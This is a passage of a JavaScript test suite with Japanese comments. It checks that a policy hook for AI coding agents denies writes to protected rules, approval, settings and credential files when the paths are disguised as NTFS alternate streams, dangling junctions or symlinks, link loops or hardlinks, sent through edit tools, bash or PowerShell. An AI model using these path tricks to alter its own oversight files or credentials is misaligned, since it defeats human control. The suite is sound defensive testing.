  for (const text of fixed) assert.deepEqual(commandRecords(text), oldRecords(text), JSON.stringify(text));
  // 語の片と、記録の操作の頭・旗の片を混ぜて並べる（頭と --id が同じ段・別の段・無い形がどれも出るように）。
  const pieces = ['node', 'node.exe', 'npm', 'npm.cmd', 'run', 'session:close', 'session:checkpoint', 'session:start', 'session', 'checkpoint', 'close', 'start',
    'log', 'logx', 'tools/harness.mjs', 'x/tools/harness.mjs', 'tools\\harness.mjs', '"tools/harness.mjs"', "'", '"', '--id', '--id=', '--idx', 'S-1', 'abc',
    ';', '&', '|', '\n', ' ', '  ', '\t', '=',
    'node tools/harness.mjs', 'node "tools/harness.mjs"', 'node.exe x/tools\\harness.mjs', 'npm run session:close', 'npm run session:checkpoint', 'npm.cmd run session:start',
    'session checkpoint', 'session close', 'session start', 'session\tclose', '--id S-2', '--id=S-3', "--id 'S-4'", '--id\nS-5', '--summary x'];
  let seed = 20351120;
  const random = () => { seed = (seed * 1103515245 + 12345) % 2147483648; return seed / 2147483648; };
  const seen = { session: 0, log: 0, start: 0 };
  for (let round = 0; round < 20000; round += 1) {
    const length = Math.floor(random() * 16);
    const text = Array.from({ length }, () => pieces[Math.floor(random() * pieces.length)]).join(random() < 0.8 ? ' ' : '');
    const records = commandRecords(text);
    assert.deepEqual(records, oldRecords(text), JSON.stringify(text));
    for (const record of records) seen[record.session ? 'session' : record.log ? 'log' : 'start'] += 1;
  }
  // 乱数の形が、3 種類の記録をどれも十分に含む。
  for (const [kind, count] of Object.entries(seen)) assert.ok(count >= 100, `${kind}: ${count} 件`);
});

test('記録の操作の読み取りは、24.9 万字でも長さに比例する時間で終わる（4 倍の長さで時間が 8 倍より小さい）', t => {
  const fill = (unit, length) => unit.repeat(Math.ceil(length / unit.length)).slice(0, length);
  const timeOf = text => {
    let best = Infinity;
    for (let round = 0; round < 3; round += 1) {
      const started = performance.now();
      commandRecords(text);
      best = Math.min(best, performance.now() - started);
    }
    return best;
  };
  for (const unit of ['npm run session:close ', 'node tools/harness.mjs session checkpoint ', 'node tools/harness.mjs session close --idx ', 'npm run session:checkpoint --id']) {
    const small = timeOf(fill(unit, 62250)), large = timeOf(fill(unit, 249000));
    assert.ok(large < Math.max(small, 20) * 8, `${JSON.stringify(unit)}: 6.2 万字 ${small.toFixed(0)} ms、24.9 万字 ${large.toFixed(0)} ms`);
    t.diagnostic(`${JSON.stringify(unit)}: 6.2 万字 ${small.toFixed(1)} ms、24.9 万字 ${large.toFixed(1)} ms`);
  }
});

// ---- 書き込み先は実体の場所に直してから判定する ----
// NTFS のストリームの指定（名前::$DATA、フォルダー::$INDEX_ALLOCATION、フォルダー:$I30:$INDEX_ALLOCATION、名前:ストリーム）・行き先の無いリンク・hardlink。
// 件数の多い表は、hook と同じ判定の関数（tools/lib/hook-policy.mjs の policyDecision）を同じ process で呼ぶ（全件で hook を起動すると数分かかるため）。
// 代表の形は hook を起動して確かめる。
const TALK = { HARNESS_LOOP_ID: '', HARNESS_DRIVE_ID: '' }, LOOP = { HARNESS_LOOP_ID: 'loop-under-test', HARNESS_DRIVE_ID: '' };
const MODES = [['対話', TALK], ['loop', LOOP]];
const judge = (root, payload, env = TALK) => policyDecision(root, { session_id: 'host-1', cwd: root, ...payload }, { env });
const hookDecision = result => result.permissionDecision ?? result.hookSpecificOutput?.permissionDecision ?? 'none';
// ストリームの指定は Windows（NTFS）だけの読み方。ほかの OS では a::$DATA は a と別の名前の普通のファイルなので、判定を変えない（下の「Windows 以外」の試験）。
const STREAMS_ONLY = process.platform !== 'win32' && 'NTFS のストリームの指定（名前::$DATA など）は Windows だけの読み方。ほかの OS では別の名前の普通のファイルなので、判定を変えない';
const WINDOWS_PATHS_ONLY = process.platform !== 'win32' && 'Windows のパスの書き方（ドライブ・8.3 形式の短い名前・junction・subst・UNC）の形。ほかの OS には無い';
// 編集の道具の形（Claude Code の Write・Edit、Copilot の create、apply_patch の 3 つの行）。
const patchInput = lines => ({ tool_name: 'apply_patch', tool_input: { input: `*** Begin Patch\n${lines}\n*** End Patch` } });
const EDIT_FORMS = [
  ['Write', path => ({ tool_name: 'Write', tool_input: { file_path: path, content: 'x' } })],
  ['Edit', path => ({ tool_name: 'Edit', tool_input: { file_path: path, old_string: 'a', new_string: 'b' } })],
  ['create', path => ({ toolName: 'create', toolArgs: { path, content: 'x' } })],
  ['apply_patch の Add File', path => patchInput(`*** Add File: ${path}\n+x`)],
  ['apply_patch の Update File', path => patchInput(`*** Update File: ${path}\n@@\n-a\n+b`)],
  ['apply_patch の Move to', path => patchInput(`*** Update File: src/a.txt\n*** Move to: ${path}\n@@\n-a\n+b`)],
];
// シェルの書き込みの形（bash のリダイレクトと cp、PowerShell の Set-Content・Copy-Item・Out-File）。
const bashTool = command => ({ tool_name: 'Bash', tool_input: { command } });
const powershellTool = command => ({ tool_name: 'PowerShell', tool_input: { command } });
const SHELL_FORMS = [
  ['bash のリダイレクト', path => bashTool(`echo x > '${path}'`)],
  ['bash の cp', path => bashTool(`cp src/a.txt '${path}'`)],
  ['PowerShell の Set-Content', path => powershellTool(`Set-Content -Path '${path}' -Value x`)],
  ['PowerShell の Copy-Item', path => powershellTool(`Copy-Item src\\a.txt '${path}'`)],
  ['PowerShell の Out-File', path => powershellTool(`'x' | Out-File -FilePath '${path}'`)],
];
// 編集の道具・bash・PowerShell から 1 つずつ（形を絞って確かめる所で使う）。
const WRITE_FORMS = [EDIT_FORMS[0], SHELL_FORMS[0], SHELL_FORMS[2]];
// 今は無い守る名前と、今は無い守るフォルダー（とその下の名前）。
const STREAM_FILES = ['CLAUDE.local.md', 'AGENTS.local.md', 'src/CLAUDE.md', 'src/AGENTS.md', '.vscode/settings.json', 'x.code-workspace', 'work/reviews/a.receipt.json', 'work/reviews/a.task-receipt.json', 'harness.config.json', 'platform.config.json'];
const STREAM_FOLDERS = [['.harness', 'x.json'], ['.vscode', 'settings.json'], ['work/approvals', 'S-1/ui-mock.json'], ['work/verdict', 'S-1.json'], ['work/drive', 'S-1.json'], ['work/project-state', 'current.json'], ['work/hook-events', 'd-deny-1.json'], ['src/.claude', 'settings.json']];
const FOLDER_STREAMS = ['::$INDEX_ALLOCATION', ':$I30:$INDEX_ALLOCATION'];
const STREAM_ABSENT = [...STREAM_FILES, ...STREAM_FOLDERS.map(([folder]) => folder)];
// [普通の書き方, ストリームの指定を付けた書き方] の組。
const streamTargets = () => [
  ...STREAM_FILES.map(name => [name, `${name}::$DATA`]),
  ...STREAM_FOLDERS.flatMap(([folder, rest]) => FOLDER_STREAMS.map(suffix => [`${folder}/${rest}`, `${folder}${suffix}/${rest}`])),
];
const labelOf = payload => `${payload.tool_name ?? payload.toolName} ${payload.tool_input?.command ?? payload.tool_input?.file_path ?? payload.toolArgs?.path ?? payload.tool_input?.input ?? ''}`;
// 普通の書き方（plain）と別の書き方（spelled）を比べる: 対話でも loop でも、どちらも deny で理由の文も同じ。
// reasonIn: 理由の文まで比べる実行の形（既定は両方）。deny である事は、どの形でも確かめる。
async function assertSameDenial(root, make, plain, spelled, label, pattern = null, { reasonIn = ['対話', 'loop'] } = {}) {
  for (const [mode, env] of MODES) {
    const expected = await judge(root, make(plain), env), actual = await judge(root, make(spelled), env);
    assert.equal(expected.action, 'deny', `${label} ${plain}（${mode}・普通の書き方）`);
    assert.equal(actual.action, 'deny', `${label} ${spelled}（${mode}）`);
    if (!reasonIn.includes(mode)) continue;
    assert.equal(actual.reason, expected.reason, `${label} ${spelled}（${mode}）: 普通の書き方と同じ理由`);
    if (pattern) assert.match(actual.reason, pattern, `${label} ${spelled}（${mode}）`);
  }
}
async function assertNone(root, payload, label = labelOf(payload)) {
  for (const [mode, env] of MODES) {
    const decision = await judge(root, payload, env);
    assert.equal(decision.action, 'none', `${label}（${mode}）: ${decision.reason ?? ''}`);
  }
}
async function assertDeny(root, payload, pattern = null, label = labelOf(payload)) {
  for (const [mode, env] of MODES) {
    const decision = await judge(root, payload, env);
    assert.equal(decision.action, 'deny', `${label}（${mode}）`);
    if (pattern) assert.match(decision.reason, pattern, `${label}（${mode}）`);
  }
}
// 実在の 8.3 形式の短い名前（folder の下の long の別名）。同じ頭の名前がある時の番号（~1〜~9）は、実体の場所で確かめて選ぶ。
// 無ければ null（ボリュームの設定で短い名前が作られない環境がある）。
function shortAlias(root, folder, stem, extension, long) {
  for (let number = 1; number <= 9; number += 1) {
    const alias = `${stem}~${number}${extension}`;
    try {
      if (realpathSync.native(join(root, folder, alias)).toLowerCase() === join(root, folder, long).toLowerCase()) return folder ? `${folder}/${alias}` : alias;
    } catch { /* この番号の短い名前は無い */ }
  }
  return null;
}

test('実体の場所 AC-01: 今は無い守る名前・守るフォルダーへ NTFS のストリームの指定を付けた書き込み先は、編集の道具のどの形（Write・Edit・create・apply_patch の Add・Update・Move to）でも普通の書き方と同じ理由で deny', { skip: STREAMS_ONLY }, async t => {
  const root = await fixture(t);
  await put(root, 'src/a.txt', 'a');
  for (const name of STREAM_ABSENT) assert.equal(existsSync(join(root, name)), false, `${name} は今は無い`);
  let pairs = 0;
  for (const [plain, spelled] of streamTargets()) {
    for (const [form, make] of EDIT_FORMS) { await assertSameDenial(root, make, plain, spelled, form); pairs += 1; }
  }
  assert.equal(pairs, (STREAM_FILES.length + STREAM_FOLDERS.length * FOLDER_STREAMS.length) * EDIT_FORMS.length);
  t.diagnostic(`比べた組（書き方 × 編集の道具の形）: ${pairs}。それぞれ対話と loop`);
  // 守る名前への名前付きのストリーム（AGENTS.md:foo）は、その名前への書き込みとして deny。
  await put(root, 'AGENTS.md', '# 規約\n');
  for (const [form, make] of EDIT_FORMS) {
    for (const path of ['AGENTS.md:foo', 'AGENTS.md:Zone.Identifier', 'CLAUDE.local.md:note']) await assertDeny(root, make(path), /直接編集できません|自律ループ/, `${form} ${path}`);
  }
  // 判定は何も作らない（まだ無いままの名前で deny になっている）。
  for (const name of STREAM_ABSENT) assert.equal(existsSync(join(root, name)), false, `${name} は判定の後も無い`);
  // 代表の形は hook を起動して確かめる（Claude Code の Write と Copilot の create）。
  for (const provider of ['claude', 'copilot']) {
    for (const [path, absent] of [['CLAUDE.local.md::$DATA', 'CLAUDE.local.md'], ['src/AGENTS.md::$DATA', 'src/AGENTS.md'], ['work/approvals::$INDEX_ALLOCATION/S-1/ui-mock.json', 'work/approvals'], ['.vscode:$I30:$INDEX_ALLOCATION/settings.json', '.vscode']]) {
      assert.equal(existsSync(join(root, absent)), false, `${absent} は今は無い`);
      const result = hook(root, provider, 'policy', editPayload(provider, path));
      assert.ok(denied(result), `${provider}: ${path}`);
      assert.match(result.permissionDecisionReason, /直接編集できません|安全装置のためエージェントが変更できません/, `${provider}: ${path}`);
    }
  }
});

test('実体の場所 AC-02: 今は無い守る名前・守るフォルダーへ NTFS のストリームの指定を付けたシェルの書き込み（bash のリダイレクトと cp、PowerShell の Set-Content・Copy-Item・Out-File）も、普通の書き方と同じ理由で deny', { skip: STREAMS_ONLY }, async t => {
  const root = await fixture(t);
  await put(root, 'src/a.txt', 'a');
  for (const name of STREAM_ABSENT) assert.equal(existsSync(join(root, name)), false, `${name} は今は無い`);
  let pairs = 0;
  for (const [plain, spelled] of streamTargets()) {
    for (const [form, make] of SHELL_FORMS) { await assertSameDenial(root, make, plain, spelled, form, /シェルからも/); pairs += 1; }
  }
  assert.equal(pairs, (STREAM_FILES.length + STREAM_FOLDERS.length * FOLDER_STREAMS.length) * SHELL_FORMS.length);
  t.diagnostic(`比べた組（書き方 × シェルの形）: ${pairs}。それぞれ対話と loop`);
  // 守る名前への名前付きのストリーム（AGENTS.md:Zone.Identifier を消す・書く）は、その名前への書き込みとして deny。
  await put(root, 'AGENTS.md', '# 規約\n');
  for (const payload of [bashTool("echo x > 'AGENTS.md:foo'"), bashTool("rm 'AGENTS.md:Zone.Identifier'"), powershellTool("Remove-Item -LiteralPath 'AGENTS.md:Zone.Identifier'"), powershellTool("Set-Content -Path 'CLAUDE.local.md:note' -Value x")]) {
    await assertDeny(root, payload, /シェルからも/);
  }
  for (const name of STREAM_ABSENT) assert.equal(existsSync(join(root, name)), false, `${name} は判定の後も無い`);
  // 代表の形は hook を起動して確かめる（Claude Code の Bash と Copilot の powershell）。
  for (const [provider, commands] of [['claude', ["echo x > 'CLAUDE.local.md::$DATA'", "cp src/a.txt 'work/approvals::$INDEX_ALLOCATION/S-1/ui-mock.json'"]], ['copilot', ["Set-Content -Path 'work/reviews/a.receipt.json::$DATA' -Value x", "Copy-Item src\\a.txt '.vscode:$I30:$INDEX_ALLOCATION/settings.json'"]]]) {
    for (const command of commands) {
      const result = hook(root, provider, 'policy', shellPayload(provider, command));
      assert.ok(denied(result), `${provider}: ${command}`);
      assert.match(result.permissionDecisionReason, /シェルからも/, `${provider}: ${command}`);
    }
  }
});

test('実体の場所 AC-03: 守らない名前のストリームの指定（src/app.ts::$DATA・src/app.ts:note）は none のままで、変更の数え方・要件の承認の前の確認・重なりの確認は実体の名前（src/app.ts）で行う', { skip: STREAMS_ONLY }, async t => {
  const root = await fixture(t);
  await put(root, 'src/app.ts', 'export {};\n');
  await put(root, 'src/a.txt', 'a');
  // 実在のファイルと、まだ無いファイル。どの形（編集の道具 6 つ・シェル 5 つ）でも止めない。
  for (const path of ['src/app.ts::$DATA', 'src/app.ts:note', 'src/new.ts::$DATA', 'src/new.ts:note']) {
    for (const [form, make] of [...EDIT_FORMS, ...SHELL_FORMS]) await assertNone(root, make(path), `${form} ${path}`);
  }
  // 変更の数え方: 書き方が違っても実体の名前 1 件として数える（まだ無いファイルも）。
  await trackEdits(root, { session_id: 'stream-1', cwd: root }, 'write', ['src/app.ts::$DATA', 'src/app.ts:note', 'src/app.ts', 'src/new.ts::$DATA', 'src/new.ts:note'], { deadline: Date.now() + 60_000 });
  assert.deepEqual(Object.keys((await readJsonOr(stateFile(root, 'stream-1'))).edits).sort(), ['src/app.ts', 'src/new.ts']);
  // hook を通した時も同じ（hook が通した後に、記録の補助が実体の名前で数える）。
  assert.equal(hookDecision(hook(root, 'claude', 'policy', editPayload('claude', 'src/app.ts:note'))), 'none');
  assert.equal(hookDecision(hook(root, 'copilot', 'policy', editPayload('copilot', 'src/app.ts::$DATA'))), 'none');
  assert.deepEqual(Object.keys((await readJsonOr(stateFile(root, 'host-1'))).edits), ['src/app.ts']);
  // 別の会話の未コミットの編集との重なりの確認: 台帳の名前（src/app.ts）に、ストリームの指定を付けた書き込み先が当たる。
  await put(root, 'work/sessions/S-a.md', sessionRecord('S-a'));
  await bindConversation(root, { provider: 'claude', id: 'conv-a', workSession: 'S-a' });
  await recordResponseEnd(root, { provider: 'claude', id: 'conv-a', dirtyFiles: ['src/app.ts'] });
  const dirty = () => ({ status: 0, stdout: ' M src/app.ts\0' });
  for (const path of ['src/app.ts', 'src/app.ts::$DATA', 'src/app.ts:note']) {
    const reason = await overlapCheck(root, 'write', [path], { session_id: 'conv-b', cwd: root }, { runGit: dirty });
    assert.match(reason ?? '', /^別の会話が未コミットで編集中のファイルです（src\/app\.ts）/, path);
  }
  assert.equal(await overlapCheck(root, 'write', ['src/other.ts::$DATA'], { session_id: 'conv-b', cwd: root }, { runGit: dirty }), null, '重ならない名前');
  // 要件の承認の前の確認: 要件の承認の受領証の無いまとまりがある間、実体の名前が製品の変更（docs/・work/ の外）なら対話で ask・無人で deny。
  // 文書（docs/）と記録（work/）のストリームの指定は、文書・記録への書き込みとして確認の対象にしない。
  const id = '20261201-000000-000-売上';
  await put(root, `docs/product/intake/${id}/intake.json`, {
    schemaVersion: 1, id, sessionId: `${id}-delivery`, title: '売上の一覧', summary: '試験', status: 'needs-answers',
    capabilities: { ui: false, dataUpdate: false, genie: false, metrics: false }, workloadSelection: { selectedIds: [], workloads: [], unknown: false },
    questions: [], decisions: [], createdAt: '2026-12-01T00:00:00Z', updatedAt: '2026-12-01T00:00:00Z', artifacts: { sessionPath: `work/sessions/${id}-delivery.md` },
  });
  const other = { session_id: 'conv-c', cwd: root }, write = EDIT_FORMS[0][1];
  for (const path of ['src/new.ts', 'src/new.ts::$DATA', 'src/new.ts:note', 'lib/x.ts::$DATA']) {
    const asked = await policyDecision(root, { ...other, ...write(path) }, { env: TALK });
    assert.equal(asked.action, 'ask', path);
    assert.match(asked.reason, /^要件の承認の前の製品の編集です: /, path);
    const stopped = await policyDecision(root, { ...other, ...write(path) }, { env: LOOP });
    assert.equal(stopped.action, 'deny', path);
    assert.match(stopped.reason, /^要件の承認の前の製品の編集は無人の実行では止めます: /, path);
  }
  for (const path of ['docs/product/requirements/x.md', 'docs/product/requirements/x.md::$DATA', 'docs/product/ui/sales.md:note', 'work/plans/sales.md::$DATA']) {
    for (const [mode, env] of MODES) assert.equal((await policyDecision(root, { ...other, ...write(path) }, { env })).action, 'none', `${path}（${mode}）`);
  }
});

test('実体の場所 AC-04: 凍結の対象（まだ無い時を含む）と案件の外の設定へ、NTFS のストリームの指定を付けて書く形も、普通の書き方と同じ理由で deny', { skip: STREAMS_ONLY }, async t => {
  const root = await fixture(t);
  await cp(join(repository, 'harness/schemas'), join(root, 'harness/schemas'), { recursive: true });
  const requirement = 'docs/product/requirements/demo.md', spec = 'docs/product/tests/demo-テスト仕様.md', checkFile = 'tests/sales.test.ts';
  const frozenText = /承認済みの審判です。変えるなら `verdict revise` で人の承認を取り直してください/;
  const sha = 'a'.repeat(64), at = '2026-11-04T00:00:00Z';
  const verdictJson = { schemaVersion: 1, session: 'S-1', requirement, requirementSha256: sha, testSpecs: [spec], hints: [], items: [{ ac: 'AC-01', task: null, checks: [{ kind: 'test', argv: ['node', '--test', checkFile], files: [checkFile] }], result: null }], baseline: { at, checksSha256: sha, allFailed: true }, createdAt: at, updatedAt: at };
  await put(root, 'work/verdict/S-1.json', verdictJson);
  await put(root, 'work/approvals/S-1/verdict-contract.json', { schemaVersion: 1, sessionId: 'S-1', gate: 'verdict-contract', decision: 'approved', actor: 'owner', evidence: 'work/evidence/human.md', decidedAt: at, verdictPath: 'work/verdict/S-1.json' });
  // 1. 承認済みの審判に属するファイル（要件・テスト仕様・検査のファイル。どれもまだ無い）。
  for (const path of [requirement, spec, checkFile]) {
    assert.equal(existsSync(join(root, path)), false, `${path} はまだ無い`);
    for (const [form, make] of WRITE_FORMS) await assertSameDenial(root, make, path, `${path}::$DATA`, form, frozenText);
  }
  // 2. 承認はあるが verdict JSON が読めない: docs/product/requirements/ と docs/product/tests/ の全体（フォルダーもまだ無い）。
  await rm(join(root, 'work/verdict/S-1.json'), { force: true });
  for (const folder of ['docs/product/tests', 'docs/product/requirements']) {
    assert.equal(existsSync(join(root, folder)), false, `${folder} はまだ無い`);
    for (const spelled of [`${folder}::$INDEX_ALLOCATION/new.md`, `${folder}:$I30:$INDEX_ALLOCATION/new.md`]) {
      for (const [form, make] of WRITE_FORMS) await assertSameDenial(root, make, `${folder}/new.md`, spelled, form, /verdict JSON が読めない/);
    }
    // ファイル名の側に付けた形は、書かれた名前のままでも止めるフォルダーの下なので、今までどおり deny（理由の中の名前は書かれたまま）。
    for (const [form, make] of WRITE_FORMS) await assertDeny(root, make(`${folder}/new.md::$DATA`), /verdict JSON が読めない/, `${form} ${folder}/new.md::$DATA`);
  }
  // 凍結の対象でない場所は今までどおり止めない。
  for (const path of ['src/jobs/load.py::$DATA', 'docs/product/ui::$INDEX_ALLOCATION/sales.md']) for (const [form, make] of WRITE_FORMS) await assertNone(root, make(path), `${form} ${path}`);
  // 3. 案件の外の設定（一時フォルダーの下のまだ無い場所。何も作らない）。編集の道具は / と \ のどちらの区切りでも。
  // 理由の文は対話で比べる。loop の編集の道具は、普通の書き方が書かれた文字列の loop の保護の理由で、別の書き方が設定の理由で deny になる
  // （loop の保護が実体の名前で見るのは根の中だけ。根の外の設定は、どの実行の形でも設定の判定が実体の場所で止める）。
  const elsewhere = join(dirname(root), `someone-${basename(root)}`).replaceAll('\\', '/');
  const settingsText = /hook・エージェント・Databricksの資格情報・エディターの自動承認の設定/;
  for (const [plain, spelled] of [[`${elsewhere}/.claude/settings.json`, `${elsewhere}/.claude::$INDEX_ALLOCATION/settings.json`], [`${elsewhere}/.claude/settings.json`, `${elsewhere}/.claude:$I30:$INDEX_ALLOCATION/settings.json`],
    [`${elsewhere}/.github/hooks/x.json`, `${elsewhere}/.github::$INDEX_ALLOCATION/hooks/x.json`], [`${elsewhere}/.claude/settings.local.json`, `${elsewhere}/.claude/settings.local.json::$DATA`]]) {
    for (const [form, make] of WRITE_FORMS) await assertSameDenial(root, make, plain, spelled, form, settingsText, { reasonIn: ['対話'] });
    await assertSameDenial(root, EDIT_FORMS[0][1], plain.replaceAll('/', '\\'), spelled.replaceAll('/', '\\'), 'Write（\\ 区切り）', settingsText, { reasonIn: ['対話'] });
  }
  assert.equal(existsSync(elsewhere), false, '一時フォルダーの下に何も作っていない');
  // 一時フォルダーの下の、設定でない場所は今までどおり止めない。
  await assertNone(root, EDIT_FORMS[0][1](`${elsewhere}/notes::$INDEX_ALLOCATION/a.md`), '一時フォルダーの下の設定でない場所');
  // 4. 試験用のホーム（一時フォルダーの下。hook を起動して ~ をそこへ向ける）の下の、まだ無い Databricks の資格情報とエージェントの設定。
  const base = await realpath(tmpdir()), home = await mkdtemp(join(base, 'harness-edit-records-home-0'));
  t.after(async () => { assert.ok(home.startsWith(base + sep)); await rm(home, { recursive: true, force: true }); });
  const env = { ...process.env, USERPROFILE: home, HOME: home };
  for (const name of ['.databrickscfg', '.claude.json']) {
    assert.equal(existsSync(join(home, name)), false, `${name} はまだ無い`);
    for (const [provider, commands] of [['claude', [`echo x > ~/${name}`, `echo x > ~/'${name}::$DATA'`, `echo x > '${home.replaceAll('\\', '/')}/${name}::$DATA'`]], ['copilot', [`Set-Content -Path ~\\${name} -Value x`, `Set-Content -Path '~\\${name}::$DATA' -Value x`, `Set-Content -Path '${home}\\${name}::$DATA' -Value x`]]]) {
      for (const command of commands) {
        const result = hook(root, provider, 'policy', shellPayload(provider, command), env);
        assert.ok(denied(result), `${provider}: ${command}`);
        assert.match(result.permissionDecisionReason, /Databricksの資格情報/, `${provider}: ${command}`);
      }
    }
    assert.equal(existsSync(join(home, name)), false, `${name} は判定の後も無い`);
  }
});

test('実体の場所: Windows 以外では、名前の中の : をストリームの指定として読まない（a::$DATA は a と別の名前の普通のファイル）', { skip: process.platform === 'win32' && 'Windows ではストリームの指定として読む（上の試験）。この試験は Windows 以外の読み方を確かめる' }, async t => {
  const root = await fixture(t);
  await put(root, 'src/a.txt', 'a');
  for (const path of ['CLAUDE.local.md::$DATA', '.harness::$INDEX_ALLOCATION/x.json', 'work/reviews/a.receipt.json::$DATA', 'src/a:b.txt']) {
    for (const [form, make] of WRITE_FORMS) await assertNone(root, make(path), `${form} ${path}`);
  }
  // 変更の数え方も書かれた名前のまま。
  await trackEdits(root, { session_id: 'posix-1', cwd: root }, 'write', ['src/app.ts:note'], { deadline: Date.now() + 60_000 });
  assert.deepEqual(Object.keys((await readJsonOr(stateFile(root, 'posix-1'))).edits), ['src/app.ts:note']);
});

test('実体の場所 AC-06: 行き先の無い junction（まだ無い守る場所を指す）を通る書き込み先は、行き先の場所で判定して普通の書き方と同じ理由で deny。辿りきれないリンク（輪・続きすぎ）も deny', { skip: process.platform !== 'win32' && 'junction は Windows の物。ほかの OS は下の symlink の試験で同じ処理を確かめる' }, async t => {
  const root = await fixture(t);
  await put(root, 'src/a.txt', 'a');
  // リンクも行き先も、試験の一時フォルダーの中だけ。
  const junction = (name, target) => {
    const made = spawnSync('cmd', ['/c', 'mklink', '/J', join(root, name), join(root, target)], { encoding: 'utf8' });
    assert.equal(made.status, 0, `${name}: ${made.stderr}`);
  };
  // 行き先はどれもまだ無い（リンクだけがある）。
  junction('src/jv', '.vscode'); junction('src/jh', '.harness'); junction('src/ja', 'work/approvals'); junction('src/jc', 'src/.claude');
  junction('src/j1', 'src/j2'); junction('src/j2', '.harness');
  junction('src/jn', 'lib-new');
  junction('src/la', 'src/lb'); junction('src/lb', 'src/la');
  for (let index = 0; index < 20; index += 1) junction(`src/c${index}`, `src/c${index + 1}`);
  const absent = ['.vscode', '.harness', 'work', 'src/.claude', 'lib-new', 'src/c20'];
  for (const target of absent) assert.equal(existsSync(join(root, target)), false, `${target} はまだ無い`);
  assert.throws(() => realpathSync.native(join(root, 'src/jv')), '行き先の無いリンクは実体の場所に直せない');
  // [普通の書き方, リンクを通る書き方]。リンクが続く形（j1 → j2 → .harness）、リンク自身を書き込み先にする形（jh）、絶対パスを含む。
  const pairs = [['.vscode/settings.json', 'src/jv/settings.json'], ['.harness/x.json', 'src/jh/x.json'], ['work/approvals/S-1/ui-mock.json', 'src/ja/S-1/ui-mock.json'], ['src/.claude/settings.json', 'src/jc/settings.json'],
    ['.harness/x.json', 'src/j1/x.json'], ['.harness', 'src/jh'], ['.harness/x.json', join(root, 'src', 'jh', 'x.json')]];
  for (const [plain, linked] of pairs) for (const [form, make] of WRITE_FORMS) await assertSameDenial(root, make, plain, linked, form);
  // 守らない場所を指す行き先の無いリンクは止めない。
  for (const [form, make] of WRITE_FORMS) await assertNone(root, make('src/jn/x.ts'), `${form} src/jn/x.ts`);
  // 輪になったリンクと、決まった回数（16 回）を超えて続くリンクは、書き込まれる場所を判定できないので deny。16 回までは辿る
  // （c4 から c20 まではリンクが 16 個、c3 からは 17 個）。
  const unresolved = /リンクの行き先を辿りきれない/;
  for (const path of ['src/la/x.ts', 'src/la', 'src/c0/x.ts']) for (const [form, make] of WRITE_FORMS) await assertDeny(root, make(path), unresolved, `${form} ${path}`);
  for (const [form, make] of WRITE_FORMS) await assertNone(root, make('src/c10/x.ts'), `${form} src/c10/x.ts`);
  await assertDeny(root, EDIT_FORMS[0][1]('src/c3/x.ts'), unresolved);
  await assertNone(root, EDIT_FORMS[0][1]('src/c4/x.ts'));
  // 判定は何も作らない（行き先はまだ無いまま）。
  for (const target of absent) assert.equal(existsSync(join(root, target)), false, `${target} は判定の後も無い`);
  // 代表の形は hook を起動して確かめる（hook が作らない行き先 .vscode・work/approvals を通る形と、輪）。
  for (const provider of ['claude', 'copilot']) {
    assert.ok(denied(hook(root, provider, 'policy', editPayload(provider, 'src/jv/settings.json'))), `${provider}: 編集の道具`);
    assert.ok(denied(hook(root, provider, 'policy', shellPayload(provider, provider === 'claude' ? 'echo x > src/ja/S-1/ui-mock.json' : 'Set-Content -Path src\\ja\\S-1\\ui-mock.json -Value x'))), `${provider}: シェル`);
    assert.ok(denied(hook(root, provider, 'policy', editPayload(provider, 'src/la/x.ts'))), `${provider}: 輪`);
  }
  for (const target of ['.vscode', 'work', 'lib-new']) assert.equal(existsSync(join(root, target)), false, `${target} は hook の後も無い`);
  // 変更は行き先の名前で数える（守らない場所を指すリンク）。
  await trackEdits(root, { session_id: 'link-1', cwd: root }, 'write', ['src/jn/x.ts'], { deadline: Date.now() + 60_000 });
  assert.deepEqual(Object.keys((await readJsonOr(stateFile(root, 'link-1'))).edits), ['lib-new/x.ts']);
});

test('実体の場所 AC-06: 行き先の無い symlink（まだ無い守る名前を指すファイルのリンク・フォルダーのリンク・相対の行き先）を通る書き込み先も、行き先の場所で判定して普通の書き方と同じ理由で deny', async t => {
  const root = await fixture(t);
  await put(root, 'src/a.txt', 'a');
  // リンクも行き先も、試験の一時フォルダーの中だけ。
  try { await symlink(join(root, 'AGENTS.local.md'), join(root, 'src/sl.md'), 'file'); }
  catch (error) {
    // Windows では、開発者モードか管理者の権限が無いと symlink を作れない。行き先の無いリンクを辿る処理は、上の junction の試験でも確かめている。
    t.diagnostic(`symlink を作れなかったので読み飛ばした（${error.code}: ${error.message}）`);
    t.skip(`symlink を作れない環境（${error.code}）`);
    return;
  }
  await symlink(join('..', 'CLAUDE.local.md'), join(root, 'src/rel.md'), 'file');
  await symlink(join(root, '.harness'), join(root, 'src/dl'), 'dir');
  await symlink(join(root, 'lib-new.ts'), join(root, 'src/ok.ts'), 'file');
  await symlink(join(root, 'src/s2.md'), join(root, 'src/s1.md'), 'file');
  await symlink(join(root, 'src/s1.md'), join(root, 'src/s2.md'), 'file');
  const absent = ['AGENTS.local.md', 'CLAUDE.local.md', '.harness', 'lib-new.ts'];
  for (const target of absent) assert.equal(existsSync(join(root, target)), false, `${target} はまだ無い`);
  for (const [plain, linked] of [['AGENTS.local.md', 'src/sl.md'], ['CLAUDE.local.md', 'src/rel.md'], ['.harness/x.json', 'src/dl/x.json'], ['AGENTS.local.md', join(root, 'src', 'sl.md')]]) {
    for (const [form, make] of WRITE_FORMS) await assertSameDenial(root, make, plain, linked, form);
  }
  // 守らない場所を指す行き先の無いリンクは止めない。輪になったリンクは、書き込まれる場所を判定できないので deny。
  for (const [form, make] of WRITE_FORMS) await assertNone(root, make('src/ok.ts'), `${form} src/ok.ts`);
  for (const [form, make] of WRITE_FORMS) await assertDeny(root, make('src/s1.md'), /リンクの行き先を辿りきれない/, `${form} 輪になったリンク`);
  for (const target of absent) assert.equal(existsSync(join(root, target)), false, `${target} は判定の後も無い`);
  for (const provider of ['claude', 'copilot']) assert.ok(denied(hook(root, provider, 'policy', editPayload(provider, 'src/sl.md'))), provider);
});

test('実体の場所 AC-07: 名前が 2 つ以上ある実在のファイル（hardlink）への書き込みは対話で ask・無人で deny、守る場所を元にした hardlink を作るコマンドは deny、名前が 1 つのファイルと守らない場所を元にしたリンクは今までどおり', async t => {
  const root = await fixture(t);
  await put(root, 'src/a.txt', 'a');
  await put(root, 'src/one.txt', '1');
  await put(root, 'AGENTS.md', '# 規約\n');
  // hardlink は、試験の一時フォルダーの中のファイル同士だけ。
  try { await link(join(root, 'src/a.txt'), join(root, 'src/hl.txt')); }
